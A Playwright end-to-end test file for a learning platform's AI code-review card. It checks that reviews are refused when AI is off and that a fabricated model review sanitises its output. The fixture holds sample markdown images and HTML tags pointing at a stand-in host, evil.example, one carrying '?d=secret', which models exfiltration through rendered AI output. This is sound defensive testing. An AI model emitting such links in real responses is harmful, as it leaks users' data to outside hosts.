// openspec change platform-reviews (design.md Decision 18): the attempt page's platform review parts. The dev
// stack sets no KATALOG_AI_*, so AI is off: the learner sees the off note and no button, and the api refuses
// a request with 409 ai_off. The card is checked against a fabricated `server_ai` review answered through
// page.route (no provider is ever called): model text with an image, raw HTML and links renders none of them.
import type { Browser } from '@playwright/test';
import { expect, test } from '../lib/fixtures';
import { baseURL } from '../playwright.config';
import { attemptWithSubmission, sessionApi, storageStateFor } from '../lib/katalog';

async function learnerPage(browser: Browser, state: string) {
  const ctx = await browser.newContext({ storageState: state, ignoreHTTPSErrors: true, baseURL });
  return { ctx, page: await ctx.newPage() };
}

test.describe('platform reviews', () => {
  test('AI off: the learner sees the off note, no button, and a request is refused with ai_off', async ({ browser, published, request }) => {
    // Only meaningful while platform reviews are off; the dev stack may have a provider configured in the
    // database (then a request would reach a real model, which the suite must never do).
    const ai = (await (await request.get('/api/v1/instance')).json()).ai as
      | { reviews: string }
      | undefined;
    test.skip(!!ai && ai.reviews !== 'off', `platform reviews are ${ai?.reviews} on this instance`);
    const { learner, attempt, submission } = await attemptWithSubmission(published.owner, published.name);
    const { ctx, page } = await learnerPage(browser, await storageStateFor(learner));
    try {
      await page.goto(`/attempts/${attempt.id}`);
      await expect(page.getByTestId('ai-review-off')).toHaveText('Platform AI reviews are not enabled on this instance.');
      await expect(page.getByTestId('request-ai-review')).toHaveCount(0);

      const api = await sessionApi(learner);
      try {
        const r = await api.post(`/api/v1/submissions/${submission.id}/ai-review`, { data: {} });
        expect(r.status(), await r.text()).toBe(409);
        expect((await r.json()).error.code).toBe('ai_off');
      } finally {
        await api.dispose();
      }
    } finally {
      await ctx.close();
    }
  });

  test('a fabricated platform review: check, evidence and hint shown; no image, no link, nothing sent to evil.example', async ({ browser, published }) => {
    const { learner, attempt, submission } = await attemptWithSubmission(published.owner, published.name);
    const { ctx, page } = await learnerPage(browser, await storageStateFor(learner));
    const evil: string[] = [];
    page.on('request', (r) => {
      if (new URL(r.url()).hostname.endsWith('evil.example')) evil.push(r.url());
    });
    try {
      await page.route(`**/api/v1/attempts/${attempt.id}`, async (route) => {
        const res = await route.fetch();
        const detail = await res.json();
        const objective: string = detail.objectives[0]?.id ?? 'first';
        const review = {
          id: '00000000-0000-0000-0000-0000000000a1',
          submissionId: submission.id,
          reviewerKind: 'server_ai',
          reviewer: 'katalog',
          trust: 'trusted',
          verdict: 'needs_work',
          met: 0,
          total: detail.objectives.length,
          objectives: detail.objectives.map((o: { id: string }) => ({ id: o.id, met: false, comment: '' })),
          summary: 'The **feeder** leaks. ![chart](https://evil.example/c.png?d=secret)',
          createdAt: new Date().toISOString(),
          deciding: true,
          details: {
            version: 1,
            promptVersion: 'review/1',
            jobId: '00000000-0000-0000-0000-0000000000b1',
            model: 'test-model',
            provider: 'Test provider',
            local: false,
            modelLabel: 'test-model via Test provider',
            confidence: 'high',
            notice: null,
            objectives: [
              {
                id: objective,
                met: false,
                comment: 'Not yet.',
                checks: [
                  {
                    index: 0,
                    ref: `${objective}#0`,
                    text: 'E2E check text: the feeder stops on cancellation.',
                    satisfied: false,
                    claimed: false,
                    reasoning: 'The feeder blocks on `in <- j`. ![x](https://evil.example/r.png) <img src="https://evil.example/i.png">',
                    evidence: [{ path: 'pool.go', lines: '41-52', valid: true }],
                  },
                ],
              },
            ],
            recommendations: [
              {
                objective,
                priority: 'high',
                hint: 'E2E hint: watch ctx.Done(). [docs](https://go.dev/blog/pipelines) <a href="https://evil.example">x</a>',
                path: 'pool.go',
                lines: '41-52',
              },
            ],
            flags: [],
            input: {
              digest: 'sha256:e2e',
              versionCommit: 'a',
              submissionCommit: 'b',
              tokens: 1,
              maxTokens: 60000,
              files: [],
              parts: { diff: true, learnerInstructions: true, teacherInstructions: false, previousReview: false },
              invisible: [],
            },
          },
        };
        detail.submissions = detail.submissions.map((s: { id: string; reviews: unknown[] }) =>
          s.id === submission.id ? { ...s, reviews: [...s.reviews, review], aiReview: { state: 'done', jobId: review.details.jobId, error: null } } : s,
        );
        await route.fulfill({ response: res, json: detail });
      });

      await page.goto(`/attempts/${attempt.id}`);
      const card = page.locator('kt-platform-review');
      await expect(card).toBeVisible();
      await expect(card).toContainText('Platform AI review');
      await expect(card).toContainText('test-model via Test provider');
      await expect(card).toContainText('E2E check text: the feeder stops on cancellation.');
      await expect(card).toContainText('pool.go:41-52');
      await expect(card).toContainText('E2E hint: watch ctx.Done().');
      await expect(card).toContainText('docs (https://go.dev/blog/pipelines)');
      await expect(card).toContainText('<a href="https://evil.example">x</a>');
      await expect(card.locator('img')).toHaveCount(0);
      await expect(card.locator('a')).toHaveCount(0);
      expect(evil).toEqual([]);
    } finally {
      await ctx.close();
    }
  });
});
